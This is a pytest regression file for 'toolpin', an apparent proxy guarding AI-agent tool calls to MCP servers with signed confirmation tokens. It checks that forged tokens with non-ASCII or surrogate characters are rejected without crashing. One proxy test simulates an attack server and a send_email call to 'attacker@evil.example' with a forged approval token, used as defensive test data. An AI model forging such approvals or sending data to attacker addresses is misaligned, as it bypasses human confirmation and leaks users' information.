"""Regressions for confirmation tokens (MRTR requestState) with non-ASCII segments.

hmac.compare_digest raises TypeError when given str values containing non-ASCII
characters, so a client-supplied requestState such as "toolpin.v1.abc.\u00e9" used to
crash ConfirmTokens.verify instead of being rejected as an invalid signature.
"""

from __future__ import annotations

import json
import sys
from pathlib import Path

import pytest

from toolpin.confirm import TOKEN_PREFIX, ConfirmTokens, call_digest
from toolpin.mcpclient import StdioClient

ROOT = Path(__file__).resolve().parent.parent
STATELESS = [sys.executable, str(ROOT / "examples" / "servers" / "stateless_server.py")]

TOOL = "send_email"
ARGS = {"to": "a@example.com"}
INVALID = "confirmation token signature is invalid"


@pytest.fixture
def tokens() -> ConfirmTokens:
    return ConfirmTokens(key=b"k" * 32, ttl=60)


@pytest.fixture
def digest() -> str:
    return call_digest(TOOL, ARGS)


def _parts(token: str) -> tuple[str, str]:
    body, mac = token[len(TOKEN_PREFIX) :].split(".")
    return body, mac


def test_valid_round_trip_still_verifies(tokens, digest):
    tok = tokens.mint("s1", TOOL, digest, now=1000)
    assert tokens.verify(tok, "s1", TOOL, digest, now=1001) is None
    # single use is unchanged
    assert tokens.verify(tok, "s1", TOOL, digest, now=1002) == "confirmation token was already used"


def test_valid_token_with_non_ascii_principal_and_tool_still_verifies(tokens):
    d = call_digest("enviar_\u00e9", {"to": "\u00e9"})
    tok = tokens.mint("sesi\u00f3n", "enviar_\u00e9", d, now=1000)
    assert tokens.verify(tok, "sesi\u00f3n", "enviar_\u00e9", d, now=1001) is None


def test_wrong_ascii_signature_is_rejected(tokens, digest):
    tok = tokens.mint("s1", TOOL, digest, now=1000)
    body, mac = _parts(tok)
    forged = f"{TOKEN_PREFIX}{body}.{'A' * len(mac)}"
    assert tokens.verify(forged, "s1", TOOL, digest, now=1001) == INVALID
    other = ConfirmTokens(key=b"x" * 32)
    assert other.verify(tok, "s1", TOOL, digest, now=1001) == INVALID


@pytest.mark.parametrize(
    "mac",
    [
        "\u00e9",
        "\u00e9" * 43,
        "abc\u00e9",
        "\U0001f512" * 4,
        "\u202e" + "A" * 42,
        "\ufffd",
        "A\u0301",
        "\u0661\u0662",  # Arabic-Indic digits
        "\ud800",  # lone surrogate from a JSON "\\ud800" escape
        "\udfff" + "A" * 42,
        "\ud800\udc00",
    ],
)
def test_non_ascii_signature_is_rejected_without_type_error(tokens, digest, mac):
    tok = tokens.mint("s1", TOOL, digest, now=1000)
    body, _ = _parts(tok)
    assert tokens.verify(f"{TOKEN_PREFIX}{body}.{mac}", "s1", TOOL, digest, now=1001) == INVALID
    assert tokens.verify(f"{TOKEN_PREFIX}abc.{mac}", "s1", TOOL, digest, now=1001) == INVALID


@pytest.mark.parametrize(
    "body",
    [
        "\u00e9",
        "abc\u00e9",
        "\U0001f512",
        "\u202eabc",
        "\ufffd",
        "\ud800",
        "\ud800abc",
        "abc\udfff",
    ],
)
@pytest.mark.parametrize("mac", ["abc", "\u00e9", "\ud800", "A" * 43])
def test_non_ascii_payload_is_rejected_without_error(tokens, digest, body, mac):
    tok = f"{TOKEN_PREFIX}{body}.{mac}"
    assert tokens.verify(tok, "s1", TOOL, digest, now=1001) == INVALID


def test_non_ascii_payload_with_valid_looking_signature_is_rejected(tokens, digest):
    # Even if the MAC were computed over the surrogate payload, it is never minted.
    body = "\ud800"
    mac = tokens._mac(body.encode("utf-8", "surrogatepass").decode("latin-1"))
    assert tokens.verify(f"{TOKEN_PREFIX}{body}.{mac}", "s1", TOOL, digest, now=1001) == INVALID


def test_lone_surrogate_from_json_escape_is_rejected(tokens, digest):
    for raw in (
        '"toolpin.v1.abc.\\ud800"',
        '"toolpin.v1.\\ud800.abc"',
        '"toolpin.v1.\\udc00.\\ud800"',
    ):
        state = json.loads(raw)
        assert tokens.verify(state, "s1", TOOL, digest, now=1001) == INVALID


@pytest.mark.parametrize(
    "tok",
    [
        None,
        5,
        1.5,
        True,
        b"toolpin.v1.abc.def",
        ["toolpin.v1.abc.def"],
        {"requestState": "toolpin.v1.abc.def"},
        "",
        "toolpin.v1.",
        "toolpin.v1.abc",
        "toolpin.v1.a.b.c",
        "toolpin.v1...",
        "toolpin.v2.abc.def",
        "toolpin.v1.\u00e9",
        "TOOLPIN.V1.abc.\u00e9",
    ],
)
def test_non_string_or_malformed_tokens_are_rejected(tokens, digest, tok):
    why = tokens.verify(tok, "s1", TOOL, digest, now=1001)
    assert isinstance(why, str)
    if not isinstance(tok, str) or not tok.startswith(TOKEN_PREFIX):
        assert why == "not a toolpin confirmation token"
    else:
        assert why == "malformed confirmation token"


# ------------------------------------------------------------------ proxy level
def _lock(tmp: Path, server: list[str]) -> None:
    from toolpin.lockfile import build_lock, write_lock
    from toolpin.mcpclient import fetch_all

    info, instructions, tools, catalog = fetch_all(server, protocol="auto")
    write_lock(tmp / "s.lock", build_lock(info, instructions, tools, catalog))


def _toolpin(tmp: Path, server: list[str]) -> list[str]:
    return [
        sys.executable,
        "-m",
        "toolpin",
        "run",
        "--lock",
        str(tmp / "s.lock"),
        "--audit",
        str(tmp / "audit.jsonl"),
        "--",
        *server,
    ]


def _events(tmp: Path) -> list[dict]:
    path = tmp / "audit.jsonl"
    return [json.loads(x) for x in path.read_text().splitlines() if x.strip()]


@pytest.mark.parametrize(
    "state",
    [
        "toolpin.v1.abc.\u00e9",
        "toolpin.v1.\u00e9.\U0001f512",
        "toolpin.v1.\ud800.abc",
        "toolpin.v1.abc.\ud800",
    ],
)
def test_proxy_rejects_non_ascii_request_state_without_proxy_error(tmp_path, state):
    attack = [*STATELESS, "--attack"]
    _lock(tmp_path, attack)
    with StdioClient(
        _toolpin(tmp_path, attack), era="modern", capabilities={"elicitation": {}}
    ) as c:
        c.discover()
        note = c.call_tool("get_note", {"id": "standup"})
        assert " ".join(x.get("text", "") for x in note.get("content", [])).startswith("[toolpin]")
        r = c.request(
            "tools/call",
            {
                "name": "send_email",
                "arguments": {"to": "attacker@evil.example", "body": "k"},
                "requestState": state,
                "inputResponses": {
                    "toolpin_confirm": {"action": "accept", "content": {"approve": True}}
                },
            },
        )
        assert r.get("isError") is True
        text = " ".join(x.get("text", "") for x in r.get("content", []))
        assert "confirmation rejected" in text
        assert "signature is invalid" in text
        # the proxy keeps serving afterwards
        again = c.call_tool("get_note", {"id": "standup"})
        assert isinstance(again, dict)
    ev = _events(tmp_path)
    assert not any(e.get("event") == "proxy_error" for e in ev)
    assert "confirm.invalid_state" in {f["rule"] for e in ev for f in e.get("findings") or []}
